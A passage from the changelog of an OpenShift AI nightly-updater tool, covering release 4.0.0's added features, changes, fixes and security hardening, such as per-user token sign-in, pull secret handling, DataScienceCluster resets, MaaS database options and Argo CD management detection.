  - **Model setup run again (3.0.0 to 4.0.0):** setting up a model that
    already existed deleted its token Secret in the check step and still
    reported success, which invalidated the model's token (the next setup
    made a new one). If you set up an existing model again, run its setup
    once more and use the new token; tokens copied before no longer work.
  - **Hard reset (4.0.0):** the DataScienceCluster was deleted in the first
    check, before the new spec's dry run, the module operator check and the
    record **Finish the hard reset** needs. A later refusal, or the DSC gone
    before the real delete, left the cluster with no DataScienceCluster and
    a message saying nothing was changed; create it again with **Create
    DataScienceCluster** or `oc create`.
  - **Remove the old tier policies (3.0.0 to 4.0.0) and the Diagnostics fix
    that recreates a leftover workload (4.0.0):** the outcome was the one
    asked for, but the check deleted already, so a later refusal said
    "Nothing was deleted" after a delete, and the fix said the workload "no
    longer exists" and wrote no activity entry.

  The dry run is now in the DeleteOptions, and the updater does not send a
  delete with DeleteOptions in its body and any of them (`dryRun`,
  `propagationPolicy`, `gracePeriodSeconds`, `orphanDependents`) in its
  query; its message then says the updater did not send the request and
  that nothing was changed.

## [4.0.0] - 2026-11-20

- **Requires a full redeploy** (template revision 7; 3.0.0 has revision 5):
  `git checkout v4.0.0 && make upgrade`, or the release's `install.sh`.
  It creates the OAuthClient users now sign in with; everyone signs in again
  once to make changes (they run with your own token, see Changed).

### Added

- **One-click cluster setup on self-managed OpenShift.** The image mirror
  (ImageDigestMirrorSet `rhoai-quay-mirror`) and the `quay.io/rhoai` entry of
  the nodes' pull secret (`openshift-config/pull-secret`) are now buttons:
  **Create the image mirror**, **Add to the nodes' pull secret**, and their
  removals. Each opens a review read with your own token and checked by a
  server-side dry run (what changes, what the nodes do, how to undo it), then
  runs with your token; the commands stay under **Do it yourself instead**.
  The pull secret change copies the token the updater already holds (never
  sent to the browser), changes only that entry, and refuses an unreadable or
  External Secrets-managed Secret. It never removes or overwrites a setup it
  did not make: Add records the entry it writes (the Secret's UID and a
  salted SHA-256 of the token, never the token, in the snapshot ConfigMap),
  and **Remove from the nodes' pull secret** takes out only that entry (the
  record, the UID and the hash must all match) and is shown only then. An
  entry someone else set (a provisioner's, say) is left: with the same token
  there is nothing to do, with another token Add refuses and offers **Check
  that the nodes can pull**, and replaces it only after a checkbox stating
  that its token is not kept and cannot be restored. When the nodes pull
  without a record the button reads **Already set up (not by this tool)**;
  the tool's own entry with an earlier token gets **Update the nodes' pull
  secret**. The card says who set the entry. An ImageDigestMirrorSet or
  ImageContentSourcePolicy that redirects `registry.redhat.io/rhoai` to
  `quay.io/rhoai` (for example a provisioner's `quay-registry`) counts as
  the mirror; Create adds no second one and Remove deletes only
  `rhoai-quay-mirror` with exactly its one mapping. Create refuses, with
  nothing changed, where its mirror would take pulls away from an existing
  mirror of a parent scope (`registry.redhat.io`, `*.redhat.io`; IDMS, ICSP
  or ITMS), naming the entry an administrator can add instead, and where an
  entry for the source sets `mirrorSourcePolicy: NeverContactSource` (the
  Machine Config Operator would refuse the whole mirror configuration). The
  reviews say the nodes update one at a time by default (the pool's
  `maxUnavailable`), that a PodDisruptionBudget can hold a removal's drain
  for up to an hour, and when a removal rolls nothing out. The
  removal command under **Do it yourself instead** says that it removes
  whatever entry is there and asks for `yes`. ROSA Classic and OpenShift Dedicated
  (detected by Red Hat SRE's `*.managed.openshift.io` webhooks, read after
  the topology, since ROSA HCP has them too) get the mirror button but not
  the pull secret one (Red Hat manages that secret); where those webhooks
  cannot be listed the pull secret actions refuse. ROSA HCP keeps the `rosa`
  instructions, and the Pull secret item says how HyperShift merges
  `additional-pull-secret` (the cluster's own entry wins; AWS and Azure
  Replace node pools only; the kubelet restarts). **Check that the nodes can
  pull** checks the catalog image by tag: OLM does not pull a cached digest
  again, so a digest could pass without the nodes' credentials. One new
  ServiceAccount rule, read-only: `list` of ImageContentSourcePolicies, so
  the status counts one as the mirror ([SECURITY.md](SECURITY.md#reading-imagecontentsourcepolicies-400)).
  Sources (each at a fixed commit): [docs/research/node-setup.md](docs/research/node-setup.md).
- **Diagnostics: "Left over from an earlier release", with fixes.** Found
  from the operator's own failure reports (DataScienceCluster, Platform and
  every module CR) and confirmed with live reads, not from a list of known
  objects (live on RHOAI 3.6.0, where the DSC was Not Ready while every
  component said Ready). **Stored field types** (`... to smd typed: errors:
  <path>: expected <type>`): a module CR still holds a value of the type an
  earlier release wrote; the problem shows each field's stored value, what
  the installed CRD says and the value after (the CRD's default, or removed
  when optional; a required field without a default has no fix), and Fix
  patches only those fields with a JSON Patch that tests each stored value,
  after a server-side dry run. It refuses when the CRD may be the older side
  (OLM wrote it for a bundle the installed operator does not ship, or it was
  written by hand), and asks for an acknowledgement when a stored value may
  not mean the same as the default. A crash-looping module operator whose
  last exit names the object's informer links to it. If the DSC still shows
  the error once the fields are valid, **Retry now** adds and removes an
  annotation on it. **Changed selector** on a Deployment, StatefulSet,
  DaemonSet or Job: Fix deletes it (UID and resourceVersion preconditions,
  after a dry run) so the operator creates it again, and waits for it to be
  back and ready; only in the applications namespace, only when its
  controller owner is a module CR (or the DSC) that reports it, and only
  while that owner's operator runs. When the tool cannot tell what the
  outage affects, you tick an acknowledgement; the new route
  `POST /api/diagnostics/fix/acknowledged` carries it, and the plain route
  refuses such fixes. All fixes run with your token; no new ServiceAccount
  permission. RUNBOOK §11.6.
- **Components: change the DataScienceCluster without the OpenShift
  console.** A tree of every component and sub-component the installed
  DataScienceCluster CRD defines (any depth: `dashboard.standard`,
  `kserve.nim`, `aigateway.modelsAsAService`, ...), each with its value in
  the DSC, the release default (the installed CSV's `alm-examples`) and what
  the operator reports, replaces the Ready/Removed lists. Each value is a
  select limited to the CRD's values; the confirmation lists exactly what
  is deployed or removed, removals run the disable checks first (fail
  closed), and a sub-component set to Managed under a parent that is not is
  offered with its parent. **The comparison with the release default** is
  always shown at the top: the release default it read (operator version
  and CSV), how many of its components the DSC has, and per kind of
  difference (Missing, Not in the installed CRD, Deploys nothing, Changed
  from the default) the count and paths or **None**, or **Not checked**
  when there is no release default; each row carries the matching label,
  whose popover says what it means and what Fix does, fields the CRD does
  not define are rows of the tree, and **Show only differences** keeps the
  rows that differ with their parents. Only real problems count as
  differences to fix, not user choices or values the API server fills in;
  **Fix** adds or removes exactly the reviewed ones. **Reset to the release
  default…**: a soft reset changes in place only what differs, keeping the
  workbench and AI hub namespaces; a hard reset (typed DSC name) deletes the
  DSC and creates the release default with the same name and namespaces,
  after validating the new spec against the live DSC in a dry run; it
  deletes it in the background, as the operator's own tests do, and waits
  up to 10 minutes until it and the module CRs and operators it owned are
  gone and the Platform reports its modules settled, never removes a finalizer and creates nothing when the old DSC
  is not gone; whatever stops it after the delete, **Finish the hard
  reset** creates exactly the object it planned. A change runs the checks
  its confirmation showed (the toggle is bound to the reviewed plan);
  removing a component that serves a CRD conversion webhook is refused
  with the `oc get` commands that check for its objects. Every change
  is a JSON Patch of only its fields (its `test` operations fail the patch
  when the DSC changed since you looked), after a server-side dry run, with
  `fieldValidation=Strict` and its own field manager
  (`rhoai-nightly-updater-components`, so Clean up never turns it back);
  refused under Argo CD, an ACM policy or Helm, in the gitops profile (which
  shows the tree read-only), and on Managed RHOAI for the hard reset.
  Diagnostics' **disable** fix now uses the same change for any component
  the CRD defines, instead of a fixed list. The hard reset deletes the DSC with your own token (no new
  ServiceAccount RBAC). Before the delete it refuses while the garbage
  collector would delete a namespace with the DSC, decided as the collector
  does: no owner of the namespace exists, is not being deleted and stays
  (does not lead to an `opendatahub.io` object), and one of them leads
  there or cannot be read. It reads the owners, of any
  kind, with your own sign-in, in the plan and the reset (the ServiceAccount
  may not read them, so on an ACM spoke, whose namespaces AppliedManifestWorks
  own, a test build refused every hard reset). The refusal names the
  namespace and its owner chain and suggests the soft reset or Fix, or says
  which owner could not be read and gives its `oc get` command; it never
  says to remove owner references. The reset dialogs compare the DSC as the API server
  stores it, so a field the installed CRD defaults is no change (the hard
  reset listed six such fields as "→ not set"); a blocked reset shows why
  first and collapses the rest; what stops working, the CRDs that cannot be
  read meanwhile and the changes are collapsed sections with counts, read
  from the plan rather than fixed text.
- **MaaS: choose the database.** PostgreSQL is customer-provided in the
  MaaS docs, so Set up asks: your PostgreSQL (only Secret
  `maas-db-config` is written; the URL is never shown, logged or kept),
  the MaaS docs' development database (`scripts/setup-database.sh`
  reproduced: one pod, no volume, keys lost when it restarts; the
  default), or a persistent development database on CloudNativePG, now
  labelled as this tool's own option (it is in neither the MaaS nor the
  RHOAI docs). A `maas-db-config` someone else wrote is used as it is; a
  CloudNativePG database an earlier build made is kept and shown as such.
  The dialog lists the development database first, warns while it is
  chosen that its keys are lost whenever it restarts, and marks the
  CloudNativePG option "Not in the MaaS docs". **Change database**
  switches between them for a database this tool set up that runs, while
  nobody else uses MaaS, after you confirm that every API key is lost
  (nothing is preselected; the loss is the dialog's data-loss alert). Set
  up never changes your PostgreSQL's URL: Change database does. Remove
  deletes only what the chosen option created. The development
  database's Secret `postgres-creds` is never read or changed: the tool
  records its UID when it creates it and deletes only that object. The
  connection URL and the development password are redacted, in every
  form, from any message an API server's refusal could quote them in.
  The status warns when the development database's pod was replaced after
  maas-api started (maas-api makes its tables only at startup).
- **MaaS: who can use the published models, and each model's limit.**
  Publish asks for the audience: everyone signed in, or groups and users
  named as your identity provider sends them (MaaS matches them exactly,
  so an OIDC group such as `/admins` works). A group without an OpenShift
  Group is a warning, while you type in the dialog and on the tab with
  the commands that create it. The model's token limit: the docs' premium
  example (100,000 tokens a day, the default) or free example (100 a
  minute), unlimited where the cluster's MaaS offers it (read from its
  MaaSSubscription CRD), or custom token rate limits checked row by row by
  the MaaSSubscription API's rules, with a summary in words. **Change
  limit** and **Change access** edit them in place after a server-side dry
  run; API keys keep working. Published models are adopted as they are
  (an earlier build's 100 tokens a minute reads as the free example). The
  subscription's description names the limits and the audience, so the
  dashboard's API-key dialog reads right. New ServiceAccount RBAC: `get`
  on Groups, for the cluster-admin-only `GET /api/resources/maas/groups`
  the dialog uses; the database's objects are written with your own
  token.
- **Set up what a feature needs on the cluster, from its tab (backend).**
  `GET /api/resources/prerequisites` reports, per feature, the parts it
  needs on the cluster, every change Set up would make, and why it cannot;
  `POST /api/resources/prerequisites/stream` makes them, after a check and
  a server-side dry run of every write. Pipelines: `aipipelines` Managed.
  MLflow: `mlflowoperator`. Playground: `ogx` and `dashboard`. Models:
  `kserve`, then the cert-manager Operator for Red Hat OpenShift as
  odh-gitops installs it (`cert-manager-operator`, `redhat-operators`,
  default channel, no AWS role ARN), then a wait until KServe sees it.
  Connectivity Link, which KServe also checks for, is reported, not
  installed: whether a model needs it depends on how it is routed. An
  installed or pending cert-manager is used as it is, wherever it is; a
  DataScienceCluster that Argo CD manages is refused. Clean up can turn
  the components back (`components`), last, each only while this tool
  still owns the field and nothing uses it; operators always stay.
- Operator installs reuse the namespace's one OperatorGroup when it gives
  an install mode the package supports (also own-namespace groups), plan
  a new one only in an install mode the package supports, and find a
  Subscription of the package in any namespace before installing.
- New ServiceAccount RBAC: `list` on Subscriptions cluster-wide
  ([SECURITY.md](SECURITY.md#feature-prerequisites)).
- **Models: choose how a model is reached.** Through the cluster's default
  inference gateway (KServe's default route, as the dashboard deploys), through
  MaaS only (refs `maas-default-gateway`, published at setup; no inference
  gateway needed), through another gateway that already admits the project
  (never changed; MaaS's and the operator's `data-science-gateway` are never
  offered), or only inside the cluster (no route; not authenticated inside the
  cluster). The tab recommends one from the cluster
  (`GET /api/resources/models/exposures`) and says why. The inference gateway
  is its own part with its own Set up and Delete: a model setup never creates
  it. Connectivity Link and its Kuadrant CR are in the Models prerequisites
  only when the chosen way goes through a gateway
  (`GET /api/resources/prerequisites?exposure=`).
- **"Can it be called?"** After a model is Ready, the tool sends it one
  minimal request (one-token chat, or one embedding) the way it is reached,
  with the model's own token, and reports "Answers requests" or the exact
  problem: 404 from vLLM (the request's `model` is not the served name),
  404 without a body (the path does not reach the model), 401, 403, 5xx, no
  answer. A setup succeeds only when it answers; **Check again** runs it on
  demand (models action `check`).
- **Stale projects on the inference gateway's list.** A project the tool
  added is taken off the list when its last model on the gateway is deleted
  (Models tab, Clean up), fail closed; the tab names listed projects no model
  uses and projects that no longer exist, with a confirmed **Remove from the
  list** (models action `disallow`).
- No new ServiceAccount RBAC for Models: "Can it be called?" reads the
  model's token Secret with your own token, during the change
  ([SECURITY.md](SECURITY.md#which-token-is-used-where)).
- **View progress on the running-operation alert.** Closing a run's
  progress dialog left only an alert that something was running. While a
  run of the Environment page (a setup, a deletion, samples, Clean up, a
  MaaS change) or Migrate storage goes on with its dialog closed, the alert
  names the run and its step ("Set up Pipelines in dev-project is running:
  step 2 of 3, Set up the S3 storage") and **View progress** opens the same
  dialog again with its steps; the focus returns to the action when it
  closes. An operation started in another tab or by another user opens a
  read-only view of what the server records (who started it, when, its
  latest progress, what it acts on) and, once it ends, how it ended. An
  RHOAI update, install or re-deploy keeps its **View progress** link to
  its progress card on the Status page.

### Changed

- **API: the discovered names are reported.** The dashboard state and its
  override carry `operatorName`/`operatorNamespace` (the dashboard module's
  operator) and `noOperatorReason`/`namespace`; the components response
  carries `applicationsNamespace`, `operatorNamespace` and
  `applicationsNamespaceError`; the status's Subscription carries its
  `namespace`. The UI names these instead of fixed ones.
- **Every change runs with your own OpenShift token.** Users sign in
  through the install's own OAuthClient `<APP_NAME>-<NAMESPACE>`
  (`grantMethod: auto`, so no "Authorize Access" page; oauth-proxy
  `--client-id`, `--client-secret-file`, `--scope=user:full`) instead of
  through the app's ServiceAccount, which the OAuth server limits to
  `user:info user:check-access`. `install.sh` creates the client and its
  Secret `<APP_NAME>-oauth-client` (an upgrade from 3.x too; uninstall
  deletes the client and revokes its sign-ins); the chart's `profile: full`
  does it with a Sync and a PostSync hook (`gitops.oauthClient.enabled`).
  The chart's gitops profile (its default) keeps the 3.x sign-in through
  the ServiceAccount (`user:info user:check-access`, no OAuthClient):
  nothing there acts with your token, so its session cannot change the
  cluster and nobody signs in again
  ([GITOPS §11](docs/GITOPS.md#sign-in-in-the-gitops-profile)). The API server
  checks each change against your RBAC and its audit log names you. Before
  a change is accepted, the app checks that your sign-in can carry it (scope
  `user:full`, not expiring within the operation's deadline); otherwise
  "Log out and log in again". **After the upgrade everyone signs in again
  once to make changes** (the old session's token can only identify you).
  A 401 or 403 to your token mid-operation says your sign-in or your
  permissions stopped it ([UPGRADING](docs/UPGRADING.md#upgrade-to-v400-changes-run-with-your-own-token),
  [RUNBOOK §4](RUNBOOK.md#4-sign-in-and-permissions)).
- **Playground: Set up can add Models as a Service models again**, with
  your own token (as in the dashboard); 3.0.1 had turned that off because
  it ran with the ServiceAccount's. The status still uses the
  ServiceAccount's token and never reaches MaaS.
- API routes named after what they do: `/api/resources/minio/*` (the
  SeaweedFS S3 storage) is `/api/resources/s3/*`, and `POST
  /api/rollback/stream` (Install a different build) is `POST
  /api/reinstall/stream`. The UI ships in the same image; a script that
  called the old paths changes them. The S3 storage's activity entries are
  `setup-s3` and `teardown-s3`; entries recorded as `setup-minio` and
  `teardown-minio` read as the new names. The note that `MINIO_IMAGE`,
  `MINIO_ROOT_USER` or `MINIO_ROOT_PASSWORD` is set but unused (retired in
  3.0.0) is gone.
- Diagnostics' "Objects the operator cannot update" no longer lists an
  object whose only failure is a changed `spec.selector` of a workload: it
  is under "Left over from an earlier release", with a Fix. An object with
  other failures as well stays there, one problem per object.
- Final review of the Environment page's wording (before release): a
  model published on the MaaS tab reads **Through MaaS while published**
  and shows its **MaaS address**; a model that cannot be called says so
  once (the alert keeps the message and **Check again**); the MaaS words
  are the dashboard's (**authorization policy**, **MaaS governance**,
  the subscription's display name) and one name per shared part
  (**Connectivity Link instance (Kuadrant)**, **MaaS gateway**,
  **Database**); **Clean up MaaS** as on every other tab; a shared part
  with a warning needs attention, and a part waiting for another is a
  grey **Waiting**; MaaS dialogs name the model by its display name, and
  messages no longer quote project names; the capacity warning uses GiB;
  the Overview's in-app step reads **Show issue in &lt;project&gt;**;
  `/environment` opens the Environment page.
- Plainer Models tab: **Model access** before the cluster checklist, each
  way described for the caller, unavailable ways say why with a link to
  fix it, its own next steps for a model reached only inside the cluster,
  the model's card first when it does not use the gateway, and the
  deletion and Clean up dialogs say when a project goes off the
  gateway's list. Prerequisites on every tab: **Needed on the cluster
  first** with Set up as the primary action, a grey Waiting, one ordered
  CLI script, the plan open in **Install and turn on**; the Overview
  plans Models for the recommended inference gateway, and a feature that
  reads Ready while its prerequisites are not needs attention.
- CI, GitLab: the image jobs build with buildah (`quay.io/buildah/stable`,
  pinned by digest; `scripts/ci-build-image.sh`) instead of kaniko, which
  is archived upstream. Same build arguments, labels, platform
  (`linux/amd64`), tags and publish rules; the tarball the crane jobs push
  is a docker-archive (uncompressed layers, a larger artifact). buildah
  needs a runner that allows user namespaces, as GitLab.com's hosted
  runners do (CONTRIBUTING.md, Automatic Image Publishing).
- Dependency updates: `renovate.json5` (weekly, grouped, never merged
  automatically) and an inert scheduled `renovate` job; CONTRIBUTING.md,
  Dependency updates, describes the Mend app and the self-hosted job.
  Pipeline schedules run that job only.
- Internal: the frontend is built and tested on current majors: Node 26
  (the Active LTS line; CI, the image and the GitHub workflows), React 19,
  TypeScript 6.0, ESLint 10 (with the eslint-community jsx-a11y plugin),
  jsdom 31 and webpack-cli 7. TypeScript 7 waits until ts-loader and
  typescript-eslint support it.

### Fixed

- **The first sign-in no longer ends in "403 Permission Denied: http: named
  cookie not present".** It happened on every first sign-in through an
  identity provider on another site (Red Hat SSO on ROSA, OIDC, GitHub), in
  every release since 1.0; **Log In** then worked. oauth-proxy's CSRF cookie
  had `SameSite=Strict`, which the browser withholds on the redirect chain
  from that site, and the callback refuses without it (openshift/oauth-proxy
  `oauthproxy.go`). The cookies are now `SameSite=Lax`, as RHOAI's own
  gateway proxy sets them; changes still need a JSON POST, which no other
  site can send (SECURITY.md, "Sessions and CSRF").
- **Argo CD: a left-over tracking annotation no longer switches features
  off.** The tool trusted `argocd.argoproj.io/tracking-id` on the catalog,
  the Subscription and the DataScienceCluster alone, so after the
  Application was deleted without cascade, OpenShift GitOps was
  uninstalled, or a cluster set up from Git was handed over, the Status
  page still said Argo CD managed them and Re-deploy, Install a different
  build and DSC changes stayed off. It now asks Argo CD: the Application
  must list the object in `status.resources`. Argo CD not installed, the
  Application gone, or an Application that no longer lists the object
  shows a small note instead and leaves every action on; a read error, a
  403, an Application Argo CD has not compared yet, or signs that an Argo
  CD on another cluster may manage this one (ACM's AppliedManifestWork API,
  ClusterRoleBinding `argocd-manager-role-binding`) keep the object managed
  and say why. Every refusal uses the same verdict
  ([RUNBOOK §13](RUNBOOK.md#13-clusters-managed-by-argo-cd)). The
  ServiceAccount (both profiles) may now `list` Argo CD Applications
  ([SECURITY: Reading Argo CD Applications](SECURITY.md#reading-argo-cd-applications-400)).
  The status pages reuse a successful list for up to 30 seconds
  (concurrent polls share one request); every change and refusal check
  lists again.
- **Argo CD with label tracking is recognised (also affected 3.x).**
  OpenShift GitOps 1.12 to 1.18 track resources by the
  `app.kubernetes.io/instance` label unless the ArgoCD CR says otherwise
  (`annotation` became the default in 1.19, gitops-operator
  `docs/upgrading.md`), so the objects they sync carry no tracking
  annotation, and every release up to 3.0.2 treated them as not managed:
  Re-deploy, Install a different build, DSC changes and the gitops
  profile's checks ran against a self-healing Argo CD that put the objects
  back. The tool now lists every Argo CD Application and treats an object
  as managed when one lists it in `status.resources` (group, kind,
  namespace, name), with or without any mark; the annotation or the label
  only names the application, and an annotation that names another object
  (Argo CD compares the group too) does not count, as in Argo CD. A
  marked object no Application here lists is left over only without signs
  of an Argo CD on another cluster; RoleBinding
  `argocd-manager-role-binding` (`argocd cluster add --namespace`) in
  RHOAI's, the catalog's or the object's namespace is now one such sign
  (the ServiceAccount may `get` RoleBindings of that one name). An
  Update under label tracking now keeps the instance label on the
  recreated Subscription. RUNBOOK §13 lists what leaves no sign.
- **The chart's PostDelete hook no longer revokes sign-ins of a running
  app.** Argo CD runs PostDelete hooks on every deletion of the
  Application, also one that keeps its resources (non-cascading,
  `preserveResourcesOnDeletion`), so the hook deleted the OAuthClient and
  signed everyone out while the app kept running. It now keeps both while
  the app's Route exists. It needs OpenShift GitOps 1.14 (Argo CD 2.12) or
  later: 2.10 and 2.11 panic on its RBAC hooks and the deletion hangs; set
  the new value `gitops.oauthClient.removeOnDelete: false` there and remove
  the client by hand (docs/GITOPS.md §7, which now also says what a failed
  hook leaves per Argo CD version). Its sync-wave annotations, which Argo
  CD ignores for PostDelete hooks, are gone.
- **docs/GITOPS.md: where to set annotation tracking on OpenShift GitOps.**
  It said `application.resourceTrackingMethod` in `argocd-cm`, which the
  operator overwrites from the ArgoCD CR: set `spec.resourceTrackingMethod`
  on the CR. The default is `label` before OpenShift GitOps 1.19.
- **RHOAI's namespaces are read from the cluster, not assumed.** The
  applications and monitoring namespaces come from the DSCInitialization
  (`spec.applicationsNamespace`, `spec.monitoring.namespace`), read once per
  30 seconds; the operator's is the namespace of the Subscription the tool
  installs. Components, Debug info, Diagnostics (RHOAI pods, certificates,
  conversion webhooks, operator-managed config), assist-rollout, the
  deployment snapshot, MLflow, pipeline server removal, the dashboard
  address, Models (CPU preset, hardware profile, KServe's gateway) and
  MaaS's derived infrastructure namespace used `redhat-ods-applications`
  or `redhat-ods-operator` by name, and the models code fell back to
  `redhat-ods-applications` when the read failed. Now a change refuses
  when the namespace cannot be read (assist-rollout allows only the
  operator namespace then), and a status shows it as unknown.
- **Dashboard Dev finds the Deployment it pauses instead of naming
  `dashboard-operator`.** The dashboard module's operator is found as the
  other module operators are (the Deployment in the applications namespace
  owned by the Platform whose ServiceAccount may update `dashboards` and
  `dashboards/finalizers`), and messages, banners and the page name it.
  The legacy flow (patching `rhods-dashboard`) is chosen only when the
  cluster definitely has no dashboard module: the component API or the
  Dashboard kind is not served, or the installed CSV owns the Dashboard CRD
  (RHOAI 3.4 and earlier). A 404 on a fixed name no longer selects it; when
  the operator cannot be identified (a read error, several candidates, its
  Deployment gone), deploy, revert and the operations' Dashboard Dev check
  refuse and change nothing. The legacy flow reads the dashboard images
  from the Deployment the installed CSV installs.
- **Components and Diagnostics: module operators are found at run time,
  not from a list of names.** The list lacked `aigateway` and
  `mcplifecycleoperator`, so on RHOAI 3.6 a hard reset or a change that
  removed either was refused ("can't confirm its operator is running").
  The operator of a module is now the Deployment in the applications
  namespace, owned by the Platform, whose ServiceAccount a
  ClusterRoleBinding lets update the module CR and its finalizers; Kueue,
  whose CRD the installed CSV owns, is the RHOAI operator's own. No such
  Deployment, several equally specific ones, a grant through `*`
  resources, or a read error still refuse the change. The same discovery
  names the operator in Platform modules, apply failures, leftovers and
  the "has not retried yet" restart, which no longer guesses a Deployment
  from its name. The ServiceAccount may now `list` ClusterRoles and
  ClusterRoleBindings (read only; SECURITY.md, "Reading RBAC to find
  module operators"); RUNBOOK §11.9.

- **Install a different build: a stuck module CR's finalizer is stripped
  by the same discovery, not a list of names.** The list lacked
  `aigateway` and `mcplifecycleoperator`, so their stuck CRs were never
  unblocked, and it named Deployments in `redhat-ods-applications` rather
  than the DSCInitialization's applications namespace. A finalizer is
  still removed only after 10 minutes of deletion and only when the
  operator is gone: the ServiceAccounts a ClusterRoleBinding lets update
  the CR and its finalizers (or status) name it, and no Deployment in
  the applications namespace runs as them, nor as any other ServiceAccount
  that may update the CR and its finalizers or status. An operator the
  tool cannot identify (Kueue, the RHOAI operator's own; a module whose
  binding is gone too) or a read error leaves the finalizer, as before
  for kinds not on the list; RUNBOOK §11.4.

- **Components: MaaS is no longer removed by a change that does not know
  it is in use.** Setting `aigateway` or `aigateway.modelsAsAService` to
  Removed, a soft or hard reset (the release default leaves both
  Removed), Diagnostics' disable fix and the version-matched repair all
  passed their checks on a cluster where this tool had set MaaS up and
  published a model (live, RHOAI 3.6), and would have taken maas-api and
  the gateway policies away: every published model and API key stops
  working. Such a change is now refused while any MaaSModelRef,
  MaaSSubscription or MaaSAuthPolicy exists or this tool's MaaS record
  shows a setup or a publication, naming them and pointing at **Clean up
  MaaS** on the MaaS tab (or keep `aigateway` Managed); a read that fails
  refuses too, and so does a list that answers 404 while discovery serves
  the MaaS API (the lists use the version discovery reports, never a
  `v1alpha1` fallback). Clean up MaaS and Change database check others'
  MaaS objects the same way. A hard reset that brings MaaS back warns that it is down
  meanwhile. No new RBAC: the lists Clean up MaaS already reads.
- **Resets keep the components you turned on.** Both reset dialogs offer
  "Keep the components you turned on (N): ...", checked by default: what
  is Managed (or Unmanaged) and deployed in the DSC but off in the release
  default keeps its value, with the parents it needs, and the plan lists
  it as "Kept: ... (you turned these on)"; toggling the option plans the
  reset again. Unchecked, the reset is the pure release default and the
  MaaS guard applies. The API takes `keepEnabled` on the plan (query) and
  on both reset requests (required; bound to the reviewed plan's token).
- Helper and error text under a field inside a radio's body (Change
  database's connection URL, custom token rate limits, the groups and users
  of Publish and Change access) sat on the field's edge: the radio group's
  stacked layout pulled it up. It now has PatternFly's spacing, as do the
  fields of Install a different build, whose helper text touched them.
- Change database and Remove MaaS name the database without nested
  parentheses: "...then permanently deletes the current one, the persistent
  development database (CloudNativePG)."
- A model set up on the Models tab **Through MaaS only** is published as
  part of its setup, and its lifecycle now follows that. **Unpublish**
  leaves it with no route (only inside the cluster), as it was set up;
  before, it put the model on KServe's default gateway, which nobody chose,
  and said it routed "as before publishing". **Delete** on the Models tab
  unpublishes it first, in the same operation; before, it refused and
  asked for Unpublish on the MaaS tab. When that unpublish stops, the model
  is not deleted. A model published on the MaaS tab still has to be
  unpublished there first.
- A model with no route of its own goes back to none when it is
  unpublished, in every case: a setup **Through MaaS only** whose publish
  stopped before it recorded anything (its Unpublish put it on KServe's
  default gateway, Delete refused it, and **Set up** again did not publish
  it), and a model set up **Only inside the cluster** and then published
  on the MaaS tab (Publish wrote only the gateway, so KServe made no route
  and the model stayed partly published). Publish now gives such a model
  its route on the MaaS gateway and records that it had none; Unpublish
  again after a route removal that stopped waiting says the model has no
  route. Models' Delete and Set up keep the log lines of the unpublish or
  publish they run.
- A model's image pull through a mirror where one source answers
  "manifest unknown" and another refuses the node's credentials is still
  waited on, but once the wait ends the setup and the Models tab offer
  **Use the newest released Red Hat image** again, worded as a
  possibility ("may not be published").
- A model's image pull that fails is waited on (2 minutes, 8 on a node that
  joined in the last 15 minutes) before the setup fails: live, a new ROSA
  node got its pull credentials a few minutes after it joined.
  A ready wait that ends during a failing image pull keeps the pull
  advice.
- KServe reporting only Connectivity Link missing no longer blocks every
  model: a model reached only inside the cluster does not need it.
- Review of Models and the prerequisites (before release):
  - Taking a project off the inference gateway's list checks, on every
    plan of the write, that no model there uses the gateway (a write
    planned again after a conflict skipped it). **Remove** runs every check
    and the dry run before its write, says when the project is not on the
    list, and refuses when the models, the Gateway or KServe's
    configuration cannot be read. Projects this tool added whose namespace
    was deleted go off the list at the next Models change or Clean up.
  - Clean up turns a component back only with the `resourceVersion` of the
    read its checks were made on, and checks again after a conflict. The
    ownership check notices someone who *changed* the component, not one
    who set it to Managed again; the dialog says the in-use check covers
    that.
  - Only gateways whose token checks the tool can read are recommended
    (in `openshift-ingress`, not `opendatahub.io/managed=false`); others are
    an explicit choice. KServe's default gateway is never assumed when its
    configuration cannot be read or names none.
  - **Can it be called?** also sends the request without a token through a
    gateway: an answer fails the check (**Answers without a token**). A
    model that cannot be called **Needs attention** on its card;
    **Check again** runs in place; results read "Checked 2 minutes ago"
    and no longer repeat themselves; older vLLM's 404 is recognised.
- **Check that the nodes can pull nightly images** no longer says the pull
  secret is missing or the image mirror (IDMS) is not configured when it
  could not read them (403, a server error, the network): it says the read
  failed and why.
- A change whose sign-in ended while it ran (the API server rejected your
  own token mid-change) said "The cluster rejected the updater's
  credentials" and to check the ServiceAccount. It now says "Your sign-in
  ended during the change": part of it may have run; sign in again, check
  the result, then run it again if it is not complete (`sign_in_ended`).
- Update, Install a different build, Refresh and Deploy a dashboard build
  titled a read they could not make before changing anything (the
  installed CSVs, the Subscription, dashboard-operator) "Blocked:
  prerequisites not met" whatever the cause. A denied read now says so
  (`forbidden`), and a sign-in that ended says that; other failures keep
  `prerequisites`.
- Diagnostics no longer reports a module operator's own Deployment as
  "last applied for version ..." (live: the MCP lifecycle operator's
  manager, stamped `platform.opendatahub.io/type=OpenDataHub` and
  `version=0.0.1` by its module framework, on OpenShift AI Self-Managed
  3.6.0). A version is compared only on Deployments whose stamped
  platform type is the installed release's name (the DataScienceCluster's
  `status.release`), as the RHOAI operator stamps it.
- Diagnostics' dead CRD conversion webhook problem named the component
  once per CRD ("here: sparkoperator, sparkoperator, sparkoperator"), and
  its advice (set the component to Managed, delete the objects, set it back
  to Removed) led back to the same state: removing a component leaves its
  CRDs, which get no owner, with the dead webhook (live: Spark's 3 CRDs, no
  objects). Each such CRD is now checked for objects (one list of at most
  one object; a list this app may not make says how to check with `oc`).
  CRDs of a removed component that hold none can be deleted, with the exact
  `oc delete crd ...` command (the operator applies them again when the
  component is set to Managed); for CRDs with objects the advice brings the
  Service back, then deletes the objects and the CRDs before the component
  is set to Removed.
- **`install.sh` checks the manifests it reads against their digests.**
  Since 3.0.2 it reads the revision label from the registry's v2 API and
  checks the config blob's digest. Now each manifest must also
  be the bytes its digest names: the pinned digest for the manifest (list),
  the list's entry for the image manifest. Redirects are followed to
  `https` only (a registry on `localhost`/`127.0.0.1` may also redirect to
  `http` there).

### Security

- **The ServiceAccount is read-mostly.** It keeps the reads every
  signed-in user's pages need, the app's own ConfigMaps, and the background
  MaaS prune job's named writes (delete the tool's MaaSModelRefs, update or
  delete its MaaSSubscription and MaaSAuthPolicy, patch the MaaS gateway and
  its options; the job now only updates existing objects and never
  creates). Gone: every create outside its namespace, every write on
  Secrets, ServiceAccounts, RBAC, namespaces, workloads, Subscriptions,
